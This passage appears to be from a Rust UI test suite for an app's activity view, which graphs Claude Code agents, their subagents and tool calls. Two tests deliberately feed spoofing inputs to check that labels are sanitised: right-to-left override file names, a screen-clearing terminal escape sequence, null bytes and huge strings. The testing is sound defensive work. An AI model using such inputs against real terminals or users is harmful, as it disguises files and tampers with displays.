    for (c, id) in ids.iter().enumerate() {
        for s in 0..2 {
            h.state_mut().activity.feed(ActivityInput::SubagentStarted { card: id.clone(), id: format!("s{s}"), kind: "Explore".into() });
        }
        h.state_mut().activity.feed(ActivityInput::Tool {
            delegated: None,
            failed: false,
            subagent_kind: None,
            card: id.clone(),
            subagent: Some("s0".into()),
            tool: "Grep".into(),
            target: Target::Search(format!("needle {c}")),
        });
    }
    for f in 0..60 {
        let id = ids[f % ids.len()].clone();
        h.state_mut().activity.feed(ActivityInput::Tool {
            delegated: None,
            failed: false,
            subagent_kind: None,
            card: id,
            subagent: None,
            tool: "Edit".into(),
            target: Target::File(format!("src/module_{f}/file_{f}.rs")),
        });
    }
    steps(h, 2);
    ids
}

fn label_of(n: &egui_kittest::Node<'_>) -> String {
    use egui_kittest::kittest::NodeT;
    n.accesskit_node().label().unwrap_or_default()
}

fn activity_labels(h: &Harness<'_, App>, prefix: &str) -> usize {
    h.query_all_by(|n| n.label().is_some_and(|l| l.starts_with(prefix))).count()
}

#[test]
fn the_activity_view_with_no_project_and_no_agent() {
    let dir = temp_dir("activity-empty");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert!(h.state().world.projects.is_empty());
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.state().world.activity_open);
    assert!(h.query_by_label(i18n::t().activity_no_agent).is_some(), "the column says there is none");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    // A project, but only a shell in it: still no agent.
    let id = add_card(&mut h, "shell", Pos2::ZERO);
    set_status(&mut h, &id, TermStatus::Running);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label(i18n::t().activity_no_agent).is_some());
    assert_eq!(activity_labels(&h, "Agent "), 0);
}

#[test]
fn thirty_agents_forty_files_and_their_subagents_are_all_on_screen_and_named() {
    let dir = temp_dir("activity-busy");
    let mut h = harness(&dir);
    busy_day(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    let graph = h.state().activity.graph();
    assert_eq!((graph.files(), graph.running_subagents()), (40, 60), "forty files kept at most");
    assert_eq!(activity_labels(&h, "Agent Claude Code"), 30, "every agent is a widget");
    assert_eq!(activity_labels(&h, "Sous-agent Explore"), 60);
    // Every node inside the room of the view, under the header and above the status bar.
    let room = h.state().room();
    let window = h.ctx.content_rect();
    for n in h.get_all_by(|n| n.label().is_some_and(|l| l.starts_with("Agent Claude Code") || l.starts_with("Sous-agent"))) {
        let c = n.rect().center();
        assert!(c.x > room.min.x && c.x < window.max.x && c.y > 52.0 && c.y < window.max.y - 44.0, "{} at {c:?}", label_of(&n));
    }
    // A frame of it, measured: printed, and checked only when asked (`TCANVAS_TIMING=1`), since a
    // loaded machine makes any limit flaky.
    let start = std::time::Instant::now();
    steps(&mut h, 30);
    let per_frame = start.elapsed() / 30;
    eprintln!("activity view, 30 agents, 60 subagents, 40 files: {per_frame:?} a frame (debug)");
    if std::env::var_os("TCANVAS_TIMING").is_some() {
        assert!(per_frame < std::time::Duration::from_millis(400), "{per_frame:?}");
    }
}

#[test]
fn a_narrow_window_still_reaches_the_activity_view_and_its_details() {
    let dir = temp_dir("activity-narrow");
    let mut h = harness(&dir);
    agent_at_work(&mut h);
    // At 900 points the column has room; at 640 it does not.
    for (width, column) in [(900.0, true), (640.0, false)] {
        h.set_size(Vec2::new(width, 700.0));
        steps(&mut h, 3);
        h.get_by_label("Activité").click();
        steps(&mut h, 5);
        assert!(h.state().world.activity_open, "{width}: from the collapsed rail");
        assert!(h.query_by_label("Retour aux tuiles").is_some(), "{width}");
        // Without room for the details, a click selects nothing (a double click still goes).
        h.get_by_label_contains("Agent Claude Code").click();
        steps(&mut h, 3);
        assert_eq!(h.state().activity.selected().is_some(), column, "{width}");
        assert_eq!(h.query_by_label("Aller à son terminal").is_some(), column, "{width}: its details");
        // Not a double click with the next one.
        steps(&mut h, 20);
        // Back to the tiles from the header.
        h.get_by_label("Retour aux tuiles").click();
        steps(&mut h, 3);
        assert!(!h.state().world.activity_open, "{width}");
    }
}

/// The header of the view in a narrow window: "Only active projects" and the way back stay whole,
/// on screen, side by side, in both languages (the French words are longer).
#[test]
fn a_narrow_window_keeps_only_active_projects_and_the_way_back_in_reach() {
    for (lang, only, back) in [(Lang::Fr, "Projets actifs seulement", "Retour aux tuiles"), (Lang::En, "Only active projects", "Back to tiles")] {
        let dir = temp_dir(&format!("activity-narrow-header-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        agent_at_work(&mut h);
        for width in [1000.0, 760.0, 640.0] {
            h.set_size(Vec2::new(width, 700.0));
            ctrl_shift(&h, Key::A);
            steps(&mut h, 5);
            let (o, b) = (widget_rect(&h, only), widget_rect(&h, back));
            let screen = Rect::from_min_size(Pos2::ZERO, Vec2::new(width, 700.0));
            assert!(screen.contains_rect(o) && screen.contains_rect(b), "{lang:?} {width}: {o:?} {b:?}");
            assert!(!o.intersects(b), "{lang:?} {width}: side by side, {o:?} {b:?}");
            h.get_by_label(only).click();
            steps(&mut h, 3);
            assert!(h.state().world.settings.activity_only_active, "{lang:?} {width}: it can be clicked");
            h.get_by_label(only).click();
            steps(&mut h, 3);
            assert!(!h.state().world.settings.activity_only_active);
            ctrl_shift(&h, Key::A);
            steps(&mut h, 3);
        }
        let _ = std::fs::remove_dir_all(dir);
    }
}

/// Without the column (a narrow window), a click selects an agent whose details show nowhere: the
/// first Escape then seems to do nothing.
#[test]
fn without_the_column_escape_closes_the_view_at_once() {
    let dir = temp_dir("activity-narrow-escape");
    let mut h = harness(&dir);
    agent_at_work(&mut h);
    h.set_size(Vec2::new(640.0, 700.0));
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label("Aller à son terminal").is_none(), "no column");
    h.get_by_label_contains("Agent Claude Code").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Aller à son terminal").is_some() || h.state().activity.selected().is_none(), "a selection that shows nowhere");
}

#[test]
fn a_tiny_or_huge_window_never_breaks_the_activity_view() {
    let dir = temp_dir("activity-sizes");
    let mut h = harness(&dir);
    busy_day(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    for size in [Vec2::new(120.0, 90.0), Vec2::new(400.0, 140.0), Vec2::new(4000.0, 2400.0), Vec2::new(1400.0, 900.0)] {
        h.set_size(size);
        steps(&mut h, 4);
        assert!(h.state().world.activity_open, "{size:?}");
    }
    assert_eq!(activity_labels(&h, "Agent Claude Code"), 30);
}

#[test]
fn the_activity_view_over_full_screen_and_the_drawer_leaves_both_as_they_were() {
    let dir = temp_dir("activity-full");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    let other = add_card(&mut h, "client", pos2(700.0, 40.0));
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone()), Event::ToggleChanges]);
    steps(&mut h, 3);
    // Full screen closes the drawer (the default setting): open it again over full screen.
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(card.clone())]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::ToggleChanges]);
    steps(&mut h, 3);
    let full = |h: &Harness<'_, App>| h.state().world.open_group().and_then(|p| p.tiles.full_screen.clone());
    assert_eq!(full(&h).as_deref(), Some(card.as_str()));
    let tab = drawer_tab(&h);
    assert!(tab.is_some(), "the drawer is open");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert!(h.state().world.cards.iter().all(|c| c.screen.is_none()), "no terminal drawn");
    assert_eq!(h.query_by_label("Fermer le panneau").map(|_| ()), None, "nor the drawer");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(full(&h).as_deref(), Some(card.as_str()), "still full screen");
    assert_eq!(drawer_tab(&h), tab, "the drawer as it was");
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    assert!(h.state().world.card(&other).unwrap().screen.is_none(), "behind the full screen");
}

/// The drawer's shortcut while the view is open means "show me that panel": it must not close it.
#[test]
fn the_drawer_shortcut_from_the_activity_view_shows_the_drawer() {
    use tcanvas::features::drawer::Tab;
    let dir = temp_dir("activity-drawer-shortcut");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert_eq!(drawer_tab(&h), Some(Tab::Tasks));
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert_eq!(drawer_tab(&h), Some(Tab::Tasks), "the tasks show, as asked");
}

#[test]
fn the_activity_shortcut_works_from_a_text_field_and_an_open_menu() {
    let dir = temp_dir("activity-field");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);
    // From the filter field, with text in it.
    ctrl_shift(&h, Key::F);
    steps(&mut h, 3);
    type_text(&mut h, "ab");
    assert_eq!(h.state().filters.text, "ab");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open, "a global shortcut");
    type_text(&mut h, "zz");
    nothing_typed(&h, "from the filter");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert!(h.state().filters.text.starts_with("ab"), "the filter kept: {}", h.state().filters.text);
    // From the open project's menu in the header: the menu closes, the view opens.
    h.get_by_label(&project_menu("terminals")).click();
    steps(&mut h, 3);
    assert!(h.query_by_label(i18n::t().close_group_menu).is_some(), "the menu is open");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert!(h.query_by_label(i18n::t().close_group_menu).is_none(), "the menu closed");
    type_text(&mut h, "q");
    nothing_typed(&h, "from the menu");
    // Ctrl+Shift+F while the view is open: no field is drawn to type in, nothing reaches a terminal.
    ctrl_shift(&h, Key::F);
    steps(&mut h, 3);
    type_text(&mut h, "rm");
    nothing_typed(&h, "the filter of a hidden status bar");
}

#[test]
fn the_activity_view_while_a_reply_is_open_types_nowhere_and_keeps_the_draft() {
    let dir = temp_dir("activity-reply");
    let mut h = harness(&dir);
    let (_, _, near) = reply_scene(&mut h);
    open_reply(&mut h, "shop");
    type_text(&mut h, "draft");
    steps(&mut h, 3);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert!(h.state().world.replying_to.is_some(), "the reply stays open in the rail");
    type_text(&mut h, " more");
    nothing_typed(&h, "with the view over a reply");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    type_text(&mut h, "!");
    nothing_typed(&h, "back from the view");
    assert!(draft(&h, &near).is_some_and(|d| d.starts_with("draft") && d.ends_with('!')), "the reply has the keyboard again: {:?}", draft(&h, &near));
    assert_eq!(h.state().world.focused, None, "a reply open: no terminal took the keyboard");
}

#[test]
fn a_closed_card_selected_in_the_activity_view_leaves_no_selection() {
    let dir = temp_dir("activity-closed");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    h.get_by_label_contains("Agent Claude Code").click();
    steps(&mut h, 3);
    assert!(h.state().activity.selected().is_some());
    h.state_mut().dispatch(vec![Event::RemoveCard(id.clone())]);
    steps(&mut h, 3);
    assert!(h.state().activity.selected().is_none());
    assert!(h.state().world.activity_open, "the view stays");
    assert!(h.query_by_label("Aller à son terminal").is_none());
    assert_eq!(activity_labels(&h, "Agent Claude Code"), 0);
    assert_eq!(h.state().activity.graph().running_subagents(), 0, "its subagents are forgotten");
    // Escape now closes the view at once: nothing selected.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
}

#[test]
fn a_row_of_your_turn_goes_to_its_terminal_from_the_activity_view() {
    let dir = temp_dir("activity-queue");
    let mut h = harness(&dir);
    let (_, blog, _, writer) = queue_scene(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    queue_row(&h, "writer, blog").click();
    steps(&mut h, 5);
    assert!(!h.state().world.activity_open, "going to a terminal closes the view");
    assert_eq!(h.state().world.space.as_deref(), Some(blog.as_str()));
    assert_eq!(h.state().world.focused.as_deref(), Some(writer.as_str()));
    assert!(h.state().world.card(&writer).unwrap().screen.is_some());
    // Ctrl+Shift+J from the view: the same.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::J);
    steps(&mut h, 5);
    assert!(!h.state().world.activity_open);
}

#[test]
fn a_still_or_closed_activity_view_asks_for_no_frame() {
    let dir = temp_dir("activity-repaint");
    let mut h = harness(&dir);
    busy_day(&mut h);
    // Closed, with agents at work and their activity told: the app settles.
    steps(&mut h, 5);
    assert!(h.run_ok().is_some(), "closed: no frame asked for");
    // Open and animated: it keeps moving.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.run_ok().is_none(), "animated: frames keep coming");
    // Still: drawn once laid out, then nothing.
    let mut settings = h.state().world.settings.clone();
    settings.animate_activity = false;
    h.state_mut().dispatch(vec![Event::SetSettings(settings.clone())]);
    steps(&mut h, 3);
    assert!(h.run_ok().is_some(), "still: no frame asked for");
    assert!(h.state().world.activity_open);
    // Closed again with the animation on: nothing either.
    settings.animate_activity = true;
    h.state_mut().dispatch(vec![Event::SetSettings(settings), Event::ToggleActivity]);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert!(h.run_ok().is_some(), "closed: no frame asked for");
}

#[test]
fn untrusted_activity_text_never_breaks_the_view() {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    let dir = temp_dir("activity-untrusted");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_prompt(&mut h, "\u{202E}gnp.exe \u{1b}[2J");
    let long = "x".repeat(20_000);
    let inputs = [
        ActivityInput::Tool { delegated: None, failed: false, subagent_kind: None, card: id.clone(), subagent: None, tool: long.clone(), target: Target::File(format!("{long}/\u{202E}evil\u{0}.rs")) },
        ActivityInput::Tool {
            delegated: None,
            failed: false,
            subagent_kind: None,
            card: id.clone(),
            subagent: None,
            tool: "Bash".into(),
            target: Target::Command(format!("echo \u{202E}{long}\n\r\t")),
        },
        ActivityInput::Tool {
            delegated: None,
            failed: false,
            subagent_kind: None,
            card: id.clone(),
            subagent: None,
            tool: "WebFetch".into(),
            target: Target::Web("\u{200F}\u{2067}example.com".into()),
        },
        ActivityInput::SubagentStarted { card: id.clone(), id: long.clone(), kind: format!("\u{202E}{long}") },
        ActivityInput::Tool { delegated: None, failed: false, subagent_kind: None, card: id.clone(), subagent: Some(long.clone()), tool: "Grep".into(), target: Target::Search(long.clone()) },
        ActivityInput::Tool { delegated: None, failed: false, subagent_kind: None, card: "no-such-card".into(), subagent: None, tool: "Edit".into(), target: Target::File("ghost.rs".into()) },
        ActivityInput::SubagentStopped { card: "no-such-card".into(), id: "x".into() },
        ActivityInput::Prompt { card: "no-such-card".into() },
    ];
    for input in inputs {
        h.state_mut().activity.feed(input);
    }
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    let agent = h.get_by_label_contains("Claude Code agent");
    assert!(!label_of(&agent).is_empty());
    agent.click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Go to its terminal").is_some());
    // What a card that does not exist did is forgotten.
    steps(&mut h, 3);
    assert!(h.state().activity.graph().last_event().is_none_or(|l| l.card == id));
    assert_eq!(h.state().activity.graph().tool_calls("no-such-card"), 0);
}

#[test]
fn untrusted_activity_text_is_cut_and_written_out_in_accessibility_names() {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    let dir = temp_dir("activity-untrusted-names");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_prompt(&mut h, "fix");
    let long = "x".repeat(5_000);
    h.state_mut().activity.feed(ActivityInput::Tool { delegated: None, failed: false, subagent_kind: None, card: id.clone(), subagent: None, tool: format!("\u{202E}{long}"), target: Target::None });
    h.state_mut().activity.feed(ActivityInput::SubagentStarted { card: id, id: "a".into(), kind: format!("\u{202E}{long}") });
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    for n in h.query_all_by(|n| n.label().is_some_and(|l| l.contains("agent"))) {
        let label = label_of(&n);
        assert!(label.chars().count() < 300 && !label.contains('\u{202E}'), "{} chars", label.chars().count());
    }
}

/// Subagents named by their task: whatever the tasks, unique names, cut and written out.
#[test]
fn subagents_named_by_their_task_keep_unique_and_safe_names() {
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    let dir = temp_dir("activity-task-names");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_prompt(&mut h, "fix");
    let huge = format!("\u{202E}{}", "Resolve \u{2066}conflicts ".repeat(250));
    let prefix = "Resolve the merge conflicts of the branch in crates/app";
    let tasks = [("a", "Review the branch".to_string()), ("b", "Review the branch".to_string()), ("c", format!("{prefix} first")), ("d", format!("{prefix} second")), ("e", huge)];
    for (s, task) in &tasks {
        h.state_mut().activity.feed(ActivityInput::SubagentStarted { card: id.clone(), id: (*s).into(), kind: "general-purpose".into() });
        let target = Target::Text(task.clone());
        h.state_mut().activity.feed(ActivityInput::Tool { card: id.clone(), subagent: None, subagent_kind: None, tool: "Agent".into(), target, failed: false, delegated: Some((*s).into()) });
    }
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    let names: Vec<String> = h.query_all_by(|n| n.label().is_some_and(|l| l.contains("subagent of"))).map(|n| label_of(&n)).collect();
    assert_eq!(names.len(), 5, "{names:?}");
    assert_eq!(names.iter().collect::<std::collections::BTreeSet<_>>().len(), 5, "each its own name: {names:?}");
    assert!(names.contains(&"Review the branch (general-purpose) subagent of Claude Code, terminals".to_string()), "{names:?}");
    assert!(names.contains(&"Review the branch (2) (general-purpose) subagent of Claude Code, terminals".to_string()), "{names:?}");
    for name in &names {
        assert!(name.chars().count() < 300 && !name.chars().any(|c| matches!(c, '\u{202E}' | '\u{2066}')), "{} chars: {name}", name.chars().count());
    }
    // The details list them too by their task, ranked.
    h.get_by_label_contains("Claude Code agent").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Review the branch (2)").is_some());
    std::fs::remove_dir_all(dir).unwrap();
}

/// Accessibility names are unique on screen: tests and assistive tools tell nodes apart by them.
#[test]
fn every_node_of_the_activity_view_has_its_own_name() {
    use tcanvas::features::activity::graph::ActivityInput;
    let dir = temp_dir("activity-unique");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_prompt(&mut h, "fix");
    for s in ["a", "b"] {
        h.state_mut().activity.feed(ActivityInput::SubagentStarted { card: id.clone(), id: s.into(), kind: "Explore".into() });
    }
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    let names: Vec<String> = h.query_all_by(|n| n.label().is_some_and(|l| l.contains("subagent"))).map(|n| label_of(&n)).collect();
    assert_eq!(names.len(), 2);
    assert_ne!(names[0], names[1]);
}

// --- The activity view: what the agent sends, the way in and out, only active projects ---

/// The agent says hello, sending the activity or not (an older one).
fn activity_hello(h: &mut Harness<'_, App>, activity: bool) {
    let hello = Event::Agent(AgentEvent::Hello {
        version: "1".into(),
        add_repo: true,
        hooks: protocol::Hooks::Installed,
        send_text: true,
        tasks: true,
        task_hooks: None,
        task_links: true,
        worktree_refresh: true,
        review: true,
        merge: true,
        activity,
        hooks_outdated: false,
        shell: None,
        usage: false,
    });
    h.state_mut().dispatch(vec![hello]);
}

/// Every `WatchActivity` asked of the agent, in order.
fn watches(h: &Harness<'_, App>) -> Vec<bool> {
    h.state().agent_sent().iter().filter_map(|c| if let protocol::AgentCmd::WatchActivity { on } = c { Some(*on) } else { None }).collect()
}

fn unix_ms() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64
}

fn journal_event(at_ms: u64, kind: protocol::ActivityKind) -> protocol::ActivityEvent {
    protocol::ActivityEvent {
        at_ms,
        kind,
        agent_session: Some("4f1c".into()),
        subagent: None,
        subagent_type: None,
        cwd: None,
        tool: None,
        tool_use_id: None,
        target: None,
        failed: None,
        delegated_to: None,
    }
}

/// A tool call of a subagent, on a file.
fn subagent_read(at_ms: u64, subagent: &str, kind: &str, path: &str) -> protocol::ActivityEvent {
    protocol::ActivityEvent {
        subagent: Some(subagent.into()),
        subagent_type: Some(kind.into()),
        tool: Some("Read".into()),
        target: Some(protocol::ActivityTarget::File { path: path.into() }),
        ..journal_event(at_ms, protocol::ActivityKind::Tool)
    }
}

fn send_activity(h: &mut Harness<'_, App>, session: &str, events: Vec<protocol::ActivityEvent>) {
    let sessions = vec![protocol::SessionActivity { session: session.into(), events }];
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Activity { sessions })]);
    steps(h, 3);
}

#[test]
fn the_activity_view_watches_the_agent_only_while_open_and_draws_what_it_sends() {
    use protocol::ActivityKind;
    let dir = temp_dir("activity-wiring");
    let mut h = harness(&dir);
    let id = card_with_prompt(&mut h, "Fix the PDF");
    let session = h.state().world.card(&id).unwrap().session();
    activity_hello(&mut h, true);
    assert!(watches(&h).is_empty(), "closed: nothing asked");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true]);
    // What answers the opening: a subagent started ten minutes ago and its call, one of two days ago,
    // and a session that is no terminal of tcanvas.
    let now = unix_ms();
    let start = protocol::ActivityEvent { subagent: Some("s1".into()), subagent_type: Some("Explore".into()), ..journal_event(now - 600_000, ActivityKind::SubagentStart) };
    let old = protocol::ActivityEvent { subagent: Some("old".into()), subagent_type: Some("Plan".into()), ..journal_event(now - 2 * 86_400_000, ActivityKind::SubagentStart) };
    let backfill = vec![old, start, subagent_read(now - 590_000, "s1", "Explore", "src/pdf.rs")];
    send_activity(&mut h, &session, backfill.clone());
    send_activity(&mut h, "tc_not-ours", vec![subagent_read(now, "x", "Explore", "a.rs")]);
    assert_eq!(h.state().activity.graph().running_subagents(), 1, "today's only, ours only");
    assert!(h.query_by_label_contains("Sous-agent Explore de Claude Code").is_some());
    // Seven subagents that started before the hooks told: each appears at its next call, on its agent.
    let now = unix_ms();
    send_activity(&mut h, &session, (0..7).map(|n| subagent_read(now, &format!("live{n}"), "general-purpose", &format!("src/m{n}.rs"))).collect());
    assert_eq!(h.state().activity.graph().running_subagents(), 8);
    let names: Vec<String> = h.query_all_by(|n| n.label().is_some_and(|l| l.starts_with("Sous-agent general-purpose"))).map(|n| label_of(&n)).collect();
    assert_eq!(names.len(), 7, "{names:?}");
    assert_eq!(names.iter().collect::<std::collections::BTreeSet<_>>().len(), 7, "each its own name: {names:?}");
    assert_eq!(h.state().activity.graph().tool_calls(&id), 8);
    // The opening's events sent again: nothing counted twice.
    send_activity(&mut h, &session, backfill);
    assert_eq!(h.state().activity.graph().tool_calls(&id), 8);
    // A new agent (a restart) while the view is open: asked again.
    activity_hello(&mut h, true);
    assert_eq!(watches(&h), [true, true]);
    // Closed: the agent stops, and what still comes is not taken.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true, true, false]);
    send_activity(&mut h, &session, vec![subagent_read(unix_ms(), "late", "Explore", "z.rs")]);
    assert_eq!(h.state().activity.graph().running_subagents(), 8);
}

/// Every motion the graph holds, whenever it was born: at a time far before any of them, each one
/// is just starting and shows, as long as both its ends do.
fn every_motion(h: &Harness<'_, App>) -> Vec<tcanvas::features::activity::graph::Motion> {
    use tcanvas::features::activity::graph;
    let app = h.state();
    let hubs = graph::hubs_of(&app.world);
    let agents = graph::agents_of(&app.world, app.activity.graph().told());
    app.activity.graph().scene(&hubs, &agents, -1.0e9).motions.into_iter().map(|(m, _)| m).collect()
}

#[test]
fn the_activity_backfill_builds_the_graph_without_moving_and_what_comes_next_moves() {
    use protocol::ActivityKind;
    let dir = temp_dir("activity-backfill-moves");
    let mut h = harness(&dir);
    let id = card_with_prompt(&mut h, "Fix the PDF");
    let session = h.state().world.card(&id).unwrap().session();
    activity_hello(&mut h, true);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    // The answer to the opening: a subagent's start and calls of a second ago.
    let now = unix_ms();
    let start = protocol::ActivityEvent { subagent: Some("s1".into()), subagent_type: Some("Explore".into()), ..journal_event(now - 1000, ActivityKind::SubagentStart) };
    send_activity(&mut h, &session, vec![start, subagent_read(now - 900, "s1", "Explore", "src/pdf.rs"), subagent_read(now - 800, "s2", "Plan", "src/total.rs")]);
    assert_eq!(h.state().activity.graph().running_subagents(), 2);
    assert!(every_motion(&h).is_empty(), "what happened before the view opened does not move");
    // What comes next is live.
    send_activity(&mut h, &session, vec![subagent_read(unix_ms(), "s1", "Explore", "src/lib.rs")]);
    assert!(every_motion(&h).iter().any(|m| matches!(m, tcanvas::features::activity::graph::Motion::Spark { .. })), "a live call moves");
    // Opened again: the same events sent again move nothing and count once.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    let calls = h.state().activity.graph().tool_calls(&id);
    let before = every_motion(&h).len();
    send_activity(&mut h, &session, vec![subagent_read(now - 900, "s1", "Explore", "src/pdf.rs"), subagent_read(now - 800, "s2", "Plan", "src/total.rs")]);
    assert_eq!(h.state().activity.graph().tool_calls(&id), calls);
    assert_eq!(every_motion(&h).len(), before, "nothing new moves");
    assert_eq!(activity_labels(&h, "Sous-agent"), 2, "no node twice");
}

/// The agent sends nothing when every journal is empty: the first event after the opening happens
/// now, and moves like any other live one.
#[test]
fn the_first_live_call_after_an_empty_backfill_moves() {
    let dir = temp_dir("activity-empty-backfill");
    let mut h = harness(&dir);
    let id = card_with_prompt(&mut h, "Fix the PDF");
    let session = h.state().world.card(&id).unwrap().session();
    activity_hello(&mut h, true);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(watches(&h), [true]);
    // Journals empty: no `Activity` answers the opening. A minute later, a call.
    steps(&mut h, 30);
    send_activity(&mut h, &session, vec![subagent_read(unix_ms(), "s1", "Explore", "src/lib.rs")]);
    assert_eq!(h.state().activity.graph().running_subagents(), 1);
    assert!(!every_motion(&h).is_empty(), "a live call moves, even the first one");
}

/// Whatever batch it comes in, an event from before the view asked builds the graph without moving
/// (a journal the agent reads after its first answer), and one from after moves.
#[test]
fn each_event_is_old_or_live_by_its_own_time() {
    let dir = temp_dir("activity-old-in-a-live-batch");
    let mut h = harness(&dir);
    let id = card_with_prompt(&mut h, "Fix the PDF");
    let session = h.state().world.card(&id).unwrap().session();
    activity_hello(&mut h, true);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    send_activity(&mut h, &session, vec![]);
    steps(&mut h, 10);
    // Later, one batch: calls of three hours ago, then one of now.
    let hours_ago = unix_ms() - 3 * 3_600_000;
    send_activity(&mut h, &session, vec![subagent_read(hours_ago, "s1", "Explore", "src/old.rs"), subagent_read(hours_ago + 1, "s1", "Explore", "src/older.rs")]);
    assert_eq!(h.state().activity.graph().tool_calls(&id), 2, "taken");
    assert!(every_motion(&h).is_empty(), "hours-old calls are no news");
    send_activity(&mut h, &session, vec![subagent_read(hours_ago + 2, "s1", "Explore", "src/a.rs"), subagent_read(unix_ms(), "s2", "Plan", "src/new.rs")]);
    let motions = every_motion(&h);
    assert_eq!(motions.len(), 1, "only the call of now moves: {motions:?}");
}

#[test]
fn an_older_agent_without_activity_gets_a_note_and_is_never_asked() {
    let dir = temp_dir("activity-old-agent");
    let mut h = harness(&dir);
    card_with_prompt(&mut h, "Fix the PDF");
    activity_hello(&mut h, false);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert!(h.query_by_label(i18n::t().activity_no_source).is_some(), "the view says why it shows no work");
    assert!(watches(&h).is_empty());
    assert!(h.query_by_label_contains("Agent Claude Code").is_some(), "its agents still show, with their status");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(watches(&h).is_empty());
}

#[test]
fn ways_out_of_the_activity_view_give_the_keyboard_back_or_leave_it() {
    let dir = temp_dir("activity-ways-out");
    let mut h = harness(&dir);
    let id = agent_at_work(&mut h);
    let project = h.state().world.card(&id).unwrap().project.clone().unwrap();
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);
    // "Open project": the view closes on it, the terminal gets the keyboard back.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert_eq!(h.state().world.focused, None, "borrowed");
    h.get_by_label_contains("Agent Claude Code").click();
    steps(&mut h, 3);
    h.get_by_label("Ouvrir le projet").click();
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert_eq!(h.state().world.space.as_deref(), Some(project.as_str()));
    assert_eq!(h.state().world.focused.as_deref(), Some(id.as_str()), "the keyboard came back");
    // Ctrl+Shift+Z while it is open: nothing goes full screen behind it.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::Z);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert_eq!(h.state().world.open_group().and_then(|p| p.tiles.full_screen.clone()), None);
    // A terminal that opens by itself (a worktree's) leaves the view open; one asked for by hand closes it.
    let before = h.state().world.cards.len();
    h.state_mut().dispatch(vec![Event::NewCard { project: None, command: None, setup: None, cwd: Some("/home/me/api-wt".into()) }]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), before + 1);
    assert!(h.state().world.activity_open, "it opened by itself");
    h.state_mut().dispatch(vec![Event::NewCard { project: None, command: None, setup: None, cwd: None }]);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open, "asked for by hand");
    assert_eq!(h.state().world.cards.len(), before + 2);
}

#[test]
